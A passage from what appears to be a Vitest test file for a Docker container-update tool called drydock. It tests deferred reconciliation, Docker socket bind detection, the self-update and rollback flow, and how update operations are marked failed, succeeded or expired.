    const storeContainer = await import('../../../store/container.js');

    // No operation row, only cross-agent row in store (agent='ml' does not match docker.agent=undefined)
    mockGetOperationById.mockReturnValue(undefined);
    (storeContainer.getContainer as any).mockReturnValue(undefined);
    (storeContainer.getContainers as any).mockReturnValue([
      { name: 'web', watcher: 'test', agent: 'ml' },
    ]);

    const reconcileSpy = vi.fn().mockResolvedValue(undefined);
    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = reconcileSpy;

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-no-match', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    // No matching container — reconcile must not be called
    expect(reconcileSpy).not.toHaveBeenCalled();

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    vi.useRealTimers();
  });

  test('deferred reconciliation throws → marks non-terminal in-progress operation as failed', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      id: 'ctr-fail',
      name: 'web',
      watcher: 'test',
      agent: undefined,
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    // First call: operation id lookup for containerId; second call: terminal guard lookup
    mockGetOperationById
      .mockReturnValueOnce({ containerId: 'ctr-fail' }) // container resolution
      .mockReturnValueOnce({ id: 'op-deferred-fail', kind: 'update', status: 'in-progress' }); // terminal guard
    (storeContainer.getContainer as any).mockReturnValue(mockContainer);

    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = vi
      .fn()
      .mockRejectedValue(new Error('reconcile exploded'));

    const warnSpy = vi.fn();
    const originalLog = docker.log;
    docker.log = {
      warn: warnSpy,
      child: vi.fn().mockReturnValue({ info: vi.fn(), warn: vi.fn(), debug: vi.fn() }),
    };

    mockMarkOperationTerminal.mockReset();

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-deferred-fail', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    expect(warnSpy).toHaveBeenCalledWith(
      expect.stringContaining('Deferred reconciliation failed for web'),
    );
    expect(mockMarkOperationTerminal).toHaveBeenCalledOnce();
    expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-deferred-fail', {
      status: 'failed',
      phase: 'failed',
      lastError: 'reconcile exploded',
    });

    docker.log = originalLog;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    mockMarkOperationTerminal.mockReset();
    vi.useRealTimers();
  });

  test('deferred reconciliation throws → does NOT call markOperationTerminal for already-terminal operation', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      id: 'ctr-already-done',
      name: 'web',
      watcher: 'test',
      agent: undefined,
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    // First call: container resolution; second call: terminal guard — status is already 'failed'
    mockGetOperationById
      .mockReturnValueOnce({ containerId: 'ctr-already-done' })
      .mockReturnValueOnce({ id: 'op-already-done', kind: 'update', status: 'failed' });
    (storeContainer.getContainer as any).mockReturnValue(mockContainer);

    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = vi
      .fn()
      .mockRejectedValue(new Error('reconcile exploded'));

    mockMarkOperationTerminal.mockReset();

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-already-done', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    expect(mockMarkOperationTerminal).not.toHaveBeenCalled();

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    mockMarkOperationTerminal.mockReset();
    vi.useRealTimers();
  });

  test('deferred reconciliation throws → does NOT call markOperationTerminal for self-update operation', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      id: 'ctr-self',
      name: 'drydock',
      watcher: 'test',
      agent: undefined,
      image: { name: 'drydock', tag: { value: '1.5.0' } },
    };
    // First call: container resolution; second call: terminal guard — kind is 'self-update'
    mockGetOperationById
      .mockReturnValueOnce({ containerId: 'ctr-self' })
      .mockReturnValueOnce({ id: 'op-self', kind: 'self-update', status: 'in-progress' });
    (storeContainer.getContainer as any).mockReturnValue(mockContainer);

    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = vi
      .fn()
      .mockRejectedValue(new Error('reconcile exploded'));

    mockMarkOperationTerminal.mockReset();

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('drydock', 'op-self', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    expect(mockMarkOperationTerminal).not.toHaveBeenCalled();

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    mockMarkOperationTerminal.mockReset();
    vi.useRealTimers();
  });

  test('falls back to the container persisted on the operation when the store has none', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const persisted = {
      name: 'web',
      watcher: 'test',
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    mockGetOperationById.mockReturnValue({ containerId: 'ctr-gone', container: persisted });
    (storeContainer.getContainer as any).mockReturnValue(undefined);
    (storeContainer.getContainers as any).mockReturnValue([]);

    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    const reconcileSpy = vi.fn().mockResolvedValue('deferred');
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = reconcileSpy;

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-persisted', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    expect(reconcileSpy).toHaveBeenCalledWith(
      expect.anything(),
      persisted,
      expect.anything(),
      'op-persisted',
    );

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    vi.useRealTimers();
  });

  test('deferred reconciliation throws → does NOT call markOperationTerminal when operation not found', async () => {
    vi.useFakeTimers();
    const storeContainer = await import('../../../store/container.js');
    const mockContainer = {
      id: 'ctr-missing-op',
      name: 'web',
      watcher: 'test',
      agent: undefined,
      image: { name: 'nginx', tag: { value: '1.0.0' } },
    };
    // First call: container resolution; second call: terminal guard returns undefined
    mockGetOperationById
      .mockReturnValueOnce({ containerId: 'ctr-missing-op' })
      .mockReturnValueOnce(undefined);
    (storeContainer.getContainer as any).mockReturnValue(mockContainer);

    const originalReconcile =
      docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation;
    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = vi
      .fn()
      .mockRejectedValue(new Error('reconcile exploded'));

    mockMarkOperationTerminal.mockReset();

    const callback = (docker as any).containerUpdateExecutor.scheduleDeferredReconciliation;
    callback('web', 'op-missing-op', 1_000);

    await vi.advanceTimersByTimeAsync(1_000);

    expect(mockMarkOperationTerminal).not.toHaveBeenCalled();

    docker.containerUpdateExecutor.reconcileInProgressContainerUpdateOperation = originalReconcile;
    mockGetOperationById.mockReset();
    mockMarkOperationTerminal.mockReset();
    vi.useRealTimers();
  });
});

describe('findDockerSocketBind', () => {
  test('should find docker socket bind', () => {
    const spec = {
      HostConfig: {
        Binds: ['/var/run/docker.sock:/var/run/docker.sock'],
      },
    };
    expect(docker.findDockerSocketBind(spec)).toBe('/var/run/docker.sock');
  });

  test('should find docker socket with custom host path', () => {
    const spec = {
      HostConfig: {
        Binds: ['/run/user/1000/docker.sock:/var/run/docker.sock'],
      },
    };
    expect(docker.findDockerSocketBind(spec)).toBe('/run/user/1000/docker.sock');
  });

  test('should return undefined when no binds', () => {
    expect(docker.findDockerSocketBind({ HostConfig: {} })).toBeUndefined();
  });

  test('should return undefined when no docker socket bind', () => {
    const spec = {
      HostConfig: {
        Binds: ['/data:/data'],
      },
    };
    expect(docker.findDockerSocketBind(spec)).toBeUndefined();
  });

  test('should return undefined when Binds is not an array', () => {
    expect(docker.findDockerSocketBind({ HostConfig: { Binds: null } })).toBeUndefined();
  });
});

describe('executeSelfUpdate', () => {
  function createSelfUpdateContext(overrides = {}) {
    const mockHelperContainer = { start: vi.fn().mockResolvedValue(undefined) };
    const mockNewContainer = {
      start: vi.fn().mockResolvedValue(undefined),
      inspect: vi.fn().mockResolvedValue({ Id: 'new-container-id' }),
      remove: vi.fn().mockResolvedValue(undefined),
    };

    const dockerApi = {
      createContainer: vi.fn().mockResolvedValue(mockHelperContainer),
      getContainer: vi.fn(),
      pull: vi.fn(async () => createPullStream()),
    };

    const currentContainer = {
      rename: vi.fn().mockResolvedValue(undefined),
      inspect: vi.fn().mockResolvedValue({
        Id: 'old-container-id',
        Name: '/drydock',
        State: { Running: true },
      }),
    };

    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/drydock',
      Config: { Image: 'ghcr.io/codeswhat/drydock:1.0.0' },
      State: { Running: true },
      HostConfig: {
        Binds: ['/var/run/docker.sock:/var/run/docker.sock'],
      },
      NetworkSettings: { Networks: {} },
    };

    vi.spyOn(docker, 'pullImage').mockResolvedValue(undefined);
    vi.spyOn(docker, 'cloneContainer').mockReturnValue({ name: 'drydock' });
    vi.spyOn(docker, 'createContainer').mockResolvedValue(mockNewContainer);

    return {
      dockerApi,
      registry: { getImageFullName: vi.fn((_img, tag) => `codeswhat/drydock:${tag}`) },
      auth: undefined,
      newImage: 'ghcr.io/codeswhat/drydock:2.0.0',
      currentContainer,
      currentContainerSpec,
      _mockHelperContainer: mockHelperContainer,
      _mockNewContainer: mockNewContainer,
      ...overrides,
    };
  }

  test('should rename old container, create new, and spawn controller helper', async () => {
    const context = createSelfUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');
    const container = createTriggerContainer({
      image: {
        name: 'codeswhat/drydock',
        registry: { name: 'ghcr' },
        tag: { value: '1.0.0' },
        digest: {},
      },
    });

    const result = await docker.executeSelfUpdate(context, container, logContainer);

    expect(result).toBe(true);
    expect(context.currentContainer.rename).toHaveBeenCalledWith({
      name: expect.stringContaining('drydock-old-'),
    });
    expect(docker.createContainer).toHaveBeenCalled();
    const helperCall = context.dockerApi.createContainer.mock.calls.find(
      (call) => call[0]?.Cmd?.[0] === 'node',
    );
    expect(helperCall).toBeDefined();
    expect(helperCall[0].Cmd).toEqual([
      'node',
      'dist/triggers/providers/docker/self-update-controller-entrypoint.js',
    ]);
    expect(helperCall[0].Env).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/^DD_SELF_UPDATE_OP_ID=/),
        'DD_SELF_UPDATE_OLD_CONTAINER_ID=old-container-id',
        'DD_SELF_UPDATE_NEW_CONTAINER_ID=new-container-id',
        'DD_SELF_UPDATE_OLD_CONTAINER_NAME=drydock',
      ]),
    );
    expect(helperCall[0].Labels).toMatchObject({
      'dd.self-update.helper': 'true',
    });
    expect(helperCall[0].HostConfig.AutoRemove).toBeUndefined();
    expect(helperCall[0].HostConfig.RestartPolicy).toEqual({
      Name: 'on-failure',
      MaximumRetryCount: 3,
    });
    expect(context._mockHelperContainer.start).toHaveBeenCalled();
  });

  test('should rollback rename when createContainer fails', async () => {
    const context = createSelfUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');
    const container = createTriggerContainer({
      image: {
        name: 'codeswhat/drydock',
        registry: { name: 'ghcr' },
        tag: { value: '1.0.0' },
        digest: {},
      },
    });

    vi.spyOn(docker, 'createContainer').mockRejectedValue(new Error('create failed'));

    await expect(docker.executeSelfUpdate(context, container, logContainer)).rejects.toThrow(
      'create failed',
    );

    // Verify rollback: old container renamed back to original name
    expect(context.currentContainer.rename).toHaveBeenCalledTimes(2);
    expect(context.currentContainer.rename).toHaveBeenLastCalledWith({ name: 'drydock' });
  });

  test('should rollback when helper container spawn fails', async () => {
    const context = createSelfUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');
    const container = createTriggerContainer({
      image: {
        name: 'codeswhat/drydock',
        registry: { name: 'ghcr' },
        tag: { value: '1.0.0' },
        digest: {},
      },
    });

    // First call is createContainer for the new drydock container (via spy on docker.createContainer)
    // Second call is dockerApi.createContainer for the helper — make it fail
    context.dockerApi.createContainer.mockRejectedValue(new Error('helper spawn failed'));
    context.dockerApi.getContainer.mockReturnValue({
      inspect: vi
        .fn()
        .mockRejectedValue(Object.assign(new Error('helper absent'), { statusCode: 404 })),
    });

    await expect(docker.executeSelfUpdate(context, container, logContainer)).rejects.toThrow(
      'helper spawn failed',
    );

    // Verify rollback: new container removed, old renamed back
    expect(context._mockNewContainer.remove).toHaveBeenCalledWith({ force: true });
    expect(context.currentContainer.rename).toHaveBeenLastCalledWith({ name: 'drydock' });
  });

  test('should rollback when inspecting new container fails', async () => {
    const context = createSelfUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');
    const container = createTriggerContainer({
      image: {
        name: 'codeswhat/drydock',
        registry: { name: 'ghcr' },
        tag: { value: '1.0.0' },
        digest: {},
      },
    });

    context._mockNewContainer.inspect.mockRejectedValue(new Error('inspect failed'));

    await expect(docker.executeSelfUpdate(context, container, logContainer)).rejects.toThrow(
      'inspect failed',
    );

    expect(context._mockNewContainer.remove).toHaveBeenCalledWith({ force: true });
    expect(context.currentContainer.rename).toHaveBeenLastCalledWith({ name: 'drydock' });
    expect(context.dockerApi.createContainer).not.toHaveBeenCalled();
  });

  test('should throw when docker socket bind not found', async () => {
    const context = createSelfUpdateContext();
    context.currentContainerSpec.HostConfig.Binds = ['/data:/data'];
    const logContainer = createMockLog('info', 'warn', 'debug');
    const container = createTriggerContainer({
      image: {
        name: 'codeswhat/drydock',
        registry: { name: 'ghcr' },
        tag: { value: '1.0.0' },
        digest: {},
      },
    });

    await expect(docker.executeSelfUpdate(context, container, logContainer)).rejects.toThrow(
      'Self-update requires the Docker socket',
    );
  });

  test('should return false in dryrun mode', async () => {
    docker.configuration = { ...configurationValid, dryrun: true };
    const context = createSelfUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');
    const container = createTriggerContainer({
      image: {
        name: 'codeswhat/drydock',
        registry: { name: 'ghcr' },
        tag: { value: '1.0.0' },
        digest: {},
      },
    });

    const result = await docker.executeSelfUpdate(context, container, logContainer);

    expect(result).toBe(false);
    expect(context.currentContainer.rename).not.toHaveBeenCalled();
  });
});

describe('extracted lifecycle delegation', () => {
  test('executeSelfUpdate should delegate to selfUpdateOrchestrator', async () => {
    const originalSelfUpdateOrchestrator = docker.selfUpdateOrchestrator;
    const execute = vi.fn().mockResolvedValue('delegated-self-update');
    docker.selfUpdateOrchestrator = { execute };
    const context = { any: 'context' };
    const container = createTriggerContainer();
    const logContainer = createMockLog('info', 'warn', 'debug');

    try {
      const result = await docker.executeSelfUpdate(context, container, logContainer, 'op-123');

      expect(execute).toHaveBeenCalledWith(context, container, logContainer, 'op-123');
      expect(result).toBe('delegated-self-update');
    } finally {
      docker.selfUpdateOrchestrator = originalSelfUpdateOrchestrator;
    }
  });

  test('maybeNotifySelfUpdate should delegate to selfUpdateOrchestrator', async () => {
    const originalSelfUpdateOrchestrator = docker.selfUpdateOrchestrator;
    const maybeNotify = vi.fn().mockResolvedValue(undefined);
    docker.selfUpdateOrchestrator = { maybeNotify };
    const container = createTriggerContainer();
    const logContainer = createMockLog('info', 'warn', 'debug');

    try {
      await docker.maybeNotifySelfUpdate(container, logContainer, 'op-123');
      expect(maybeNotify).toHaveBeenCalledWith(container, logContainer, 'op-123');
    } finally {
      docker.selfUpdateOrchestrator = originalSelfUpdateOrchestrator;
    }
  });

  test('markSelfUpdateOperationFailed should call markOperationTerminal with failed status', async () => {
    mockMarkOperationTerminal.mockReturnValue(undefined);

    await docker.markSelfUpdateOperationFailed('op-stuck-123', 'pull failed: connection refused');

    expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-stuck-123', {
      status: 'failed',
      lastError: 'pull failed: connection refused',
    });
  });

  test('finalizeObservedHelperOperation durably records helper success, rollback, and failure', async () => {
    mockMarkOperationTerminal
      .mockReturnValueOnce({ id: 'op-success', status: 'succeeded' })
      .mockReturnValueOnce({ id: 'op-rollback', status: 'rolled-back' })
      .mockReturnValueOnce({ id: 'op-failed', status: 'failed' })
      .mockReturnValueOnce({ id: 'op-failed-without-error', status: 'failed' });

    await docker.finalizeObservedHelperOperation('op-success', 'succeeded');
    await docker.finalizeObservedHelperOperation(
      'op-rollback',
      'rolled-back',
      'Self-update helper completed rollback',
    );
    await docker.finalizeObservedHelperOperation('op-failed', 'failed', 'helper deadline');
    await docker.finalizeObservedHelperOperation('op-failed-without-error', 'failed');

    expect(mockMarkOperationTerminal).toHaveBeenNthCalledWith(1, 'op-success', {
      status: 'succeeded',
      phase: 'succeeded',
    });
    expect(mockMarkOperationTerminal).toHaveBeenNthCalledWith(2, 'op-rollback', {
      status: 'rolled-back',
      phase: 'rolled-back',
      lastError: 'Self-update helper completed rollback',
    });
    expect(mockMarkOperationTerminal).toHaveBeenNthCalledWith(3, 'op-failed', {
      status: 'failed',
      phase: 'failed',
      lastError: 'helper deadline',
    });
  });

  test('finalizeObservedHelperOperation rejects missing or conflicting durable state', async () => {
    mockMarkOperationTerminal
      .mockReturnValueOnce(undefined)
      .mockReturnValueOnce({ id: 'op-conflict', status: 'failed' });

    await expect(docker.finalizeObservedHelperOperation('op-missing', 'succeeded')).rejects.toThrow(
      'Failed to durably finalize observed helper operation op-missing',
    );
    await expect(
      docker.finalizeObservedHelperOperation('op-conflict', 'rolled-back'),
    ).rejects.toThrow('Failed to durably finalize observed helper operation op-conflict');
  });

  test('executeContainerUpdate should delegate to containerUpdateExecutor', async () => {
    const originalContainerUpdateExecutor = docker.containerUpdateExecutor;
    const execute = vi.fn().mockResolvedValue('delegated-container-update');
    docker.containerUpdateExecutor = { execute };
    const context = { any: 'context' };
    const container = createTriggerContainer();
    const logContainer = createMockLog('info', 'warn', 'debug');

    try {
      const result = await docker.executeContainerUpdate(context, container, logContainer);

      expect(execute).toHaveBeenCalledWith(context, container, logContainer, undefined, undefined);
      expect(result).toBe('delegated-container-update');
    } finally {
      docker.containerUpdateExecutor = originalContainerUpdateExecutor;
    }
  });

  test('executeContainerUpdate should forward runtimeContext when provided', async () => {
    const originalContainerUpdateExecutor = docker.containerUpdateExecutor;
    const execute = vi.fn().mockResolvedValue('delegated-with-runtime');
    docker.containerUpdateExecutor = { execute };
    const context = { any: 'context' };
    const container = createTriggerContainer();
    const logContainer = createMockLog('info', 'warn', 'debug');
    const runtimeContext = { composeFile: '/tmp/docker-compose.yml' };

    try {
      const result = await docker.executeContainerUpdate(
        context,
        container,
        logContainer,
        runtimeContext,
      );

      expect(execute).toHaveBeenCalledWith(
        context,
        container,
        logContainer,
        runtimeContext,
        undefined,
      );
      expect(result).toBe('delegated-with-runtime');
    } finally {
      docker.containerUpdateExecutor = originalContainerUpdateExecutor;
    }
  });

  test('runContainerUpdateLifecycle should delegate to updateLifecycleExecutor', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockResolvedValue(undefined);
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();
    const runtimeContext = { composeFile: '/tmp/docker-compose.yml' };

    try {
      await docker.runContainerUpdateLifecycle(container, runtimeContext);

      expect(run).toHaveBeenCalledWith(container, runtimeContext);
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should terminalize an active requested operation on success', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockResolvedValue(true);
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValue({
      id: 'queued-op-success-1',
      status: 'in-progress',
      phase: 'pulling',
    });

    try {
      await docker.runContainerUpdateLifecycle(container, { operationId: 'queued-op-success-1' });

      expect(mockMarkOperationTerminal).toHaveBeenCalledWith('queued-op-success-1', {
        status: 'succeeded',
        phase: 'succeeded',
      });
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should terminalize a requested operation nested in compose runtime context', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockResolvedValue(true);
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValue({
      id: 'queued-compose-op-success-1',
      status: 'in-progress',
      phase: 'pulling',
    });

    try {
      await docker.runContainerUpdateLifecycle(container, {
        composeFile: '/opt/drydock/test/stack.yml',
        service: 'web',
        runtimeContext: { operationId: 'queued-compose-op-success-1' },
      });

      expect(mockMarkOperationTerminal).toHaveBeenCalledWith('queued-compose-op-success-1', {
        status: 'succeeded',
        phase: 'succeeded',
      });
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should not terminalize when the requested operation is gone on success', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockResolvedValue(true);
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValue(undefined);

    try {
      await docker.runContainerUpdateLifecycle(container, { operationId: 'missing-op-success-1' });

      expect(mockMarkOperationTerminal).not.toHaveBeenCalled();
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should mark a queued requested operation failed when lifecycle throws', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockRejectedValue(new Error('scan failed hard'));
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValue({
      id: 'queued-op-1',
      status: 'queued',
      phase: 'queued',
    });

    try {
      await expect(
        docker.runContainerUpdateLifecycle(container, { operationId: 'queued-op-1' }),
      ).rejects.toThrow('scan failed hard');

      expect(mockMarkOperationTerminal).toHaveBeenCalledWith('queued-op-1', {
        status: 'failed',
        phase: 'failed',
        lastError: 'scan failed hard',
      });
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should mark a batched requested operation failed when lifecycle throws', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockRejectedValue(new Error('hook failed hard'));
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValue({
      id: 'queued-op-batch-1',
      status: 'queued',
      phase: 'queued',
    });

    try {
      await expect(
        docker.runContainerUpdateLifecycle(container, {
          operationIds: { [container.id]: 'queued-op-batch-1' },
        }),
      ).rejects.toThrow('hook failed hard');

      expect(mockMarkOperationTerminal).toHaveBeenCalledWith('queued-op-batch-1', {
        status: 'failed',
        phase: 'failed',
        lastError: 'hook failed hard',
      });
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should not override deferred reconciliation state on thrown lifecycle errors', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockRejectedValue(new Error('connect ECONNRESET'));
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValue({
      id: 'op-deferred-1',
      status: 'in-progress',
      phase: 'rollback-deferred',
    });

    try {
      await expect(
        docker.runContainerUpdateLifecycle(container, { operationId: 'op-deferred-1' }),
      ).rejects.toThrow('connect ECONNRESET');

      expect(mockMarkOperationTerminal).not.toHaveBeenCalled();
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should not re-terminalize an already terminal operation when lifecycle throws', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockRejectedValue(new Error('hook failed hard'));
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValue({
      id: 'op-terminal-1',
      status: 'failed',
      phase: 'failed',
    });

    try {
      await expect(
        docker.runContainerUpdateLifecycle(container, { operationId: 'op-terminal-1' }),
      ).rejects.toThrow('hook failed hard');

      expect(mockMarkOperationTerminal).not.toHaveBeenCalled();
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  test('runContainerUpdateLifecycle should leave self-update terminalization to the finalize callback', async () => {
    const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
    const run = vi.fn().mockRejectedValue(new Error('post-spawn cleanup failed'));
    docker.updateLifecycleExecutor = { run };
    const container = createTriggerContainer();

    mockGetOperationById.mockReturnValueOnce({
      id: 'op-self-1',
      status: 'in-progress',
      phase: 'prepare',
      kind: 'self-update',
    });

    try {
      await expect(
        docker.runContainerUpdateLifecycle(container, { operationId: 'op-self-1' }),
      ).rejects.toThrow('post-spawn cleanup failed');

      expect(mockMarkOperationTerminal).not.toHaveBeenCalled();

      mockGetOperationById.mockReturnValueOnce({
        id: 'op-self-1',
        status: 'in-progress',
        phase: 'prepare',
        kind: 'self-update',
      });

      const handler = createFinalizeSelfUpdateHandler();
      const req = createMockRequest({
        socket: { remoteAddress: '127.0.0.1' },
        header: (name: string) =>
          name.toLowerCase() === SELF_UPDATE_FINALIZE_SECRET_HEADER
            ? getSelfUpdateFinalizeSecret()
            : undefined,
        body: {
          operationId: 'op-self-1',
          status: 'succeeded',
          phase: 'succeeded',
        },
      });
      const res = createMockResponse();
      mockMarkOperationTerminal.mockReturnValueOnce({
        id: 'op-self-1',
        status: 'succeeded',
        phase: 'succeeded',
      });

      await handler(req, res);

      expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-self-1', {
        status: 'succeeded',
        phase: 'succeeded',
      });
      expect(res.status).toHaveBeenCalledWith(202);
    } finally {
      docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
    }
  });

  // Issue #410 Part C — outer-catch reclassification tests
  describe('runContainerUpdateLifecycle outer-catch expired reclassification (issue #410)', () => {
    test('marks operation expired (not failed) when lifecycle throws "no longer exists" AND a recent success exists', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const noLongerExistsError = new Error(
        'Unable to refresh compose service web from /app/docker-compose.yml because container web no longer exists',
      );
      const run = vi.fn().mockRejectedValue(noLongerExistsError);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web' });

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-vanish-1',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });
      // A recent succeeded op for the same container name
      mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue({
        id: 'prev-op',
        containerName: 'web',
        status: 'succeeded',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-compose-vanish-1' }),
        ).rejects.toThrow('no longer exists');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-compose-vanish-1',
          expect.objectContaining({ status: 'expired' }),
        );
        expect(mockMarkOperationTerminal).not.toHaveBeenCalledWith(
          'op-compose-vanish-1',
          expect.objectContaining({ status: 'failed' }),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
        mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);
      }
    });

    test('marks operation expired when lifecycle throws a Docker 404 AND a recent success exists', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const docker404Error = Object.assign(new Error('No such container: web'), {
        statusCode: 404,
      });
      const run = vi.fn().mockRejectedValue(docker404Error);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web' });

      mockGetOperationById.mockReturnValue({
        id: 'op-404-outer-1',
        containerName: 'web',
        status: 'queued',
        phase: 'queued',
      });
      mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue({
        id: 'prev-op',
        containerName: 'web',
        status: 'succeeded',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-404-outer-1' }),
        ).rejects.toThrow('No such container');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-404-outer-1',
          expect.objectContaining({ status: 'expired' }),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
        mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);
      }
    });

    test('marks operation expired when lifecycle throws a 409 conflict AND a recent success exists', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const conflict409Error = Object.assign(new Error('Container update already in progress'), {
        response: { status: 409 },
      });
      const run = vi.fn().mockRejectedValue(conflict409Error);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web' });

      mockGetOperationById.mockReturnValue({
        id: 'op-409-outer-1',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });
      mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue({
        id: 'prev-op',
        containerName: 'web',
        status: 'succeeded',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-409-outer-1' }),
        ).rejects.toThrow('already in progress');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-409-outer-1',
          expect.objectContaining({ status: 'expired' }),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
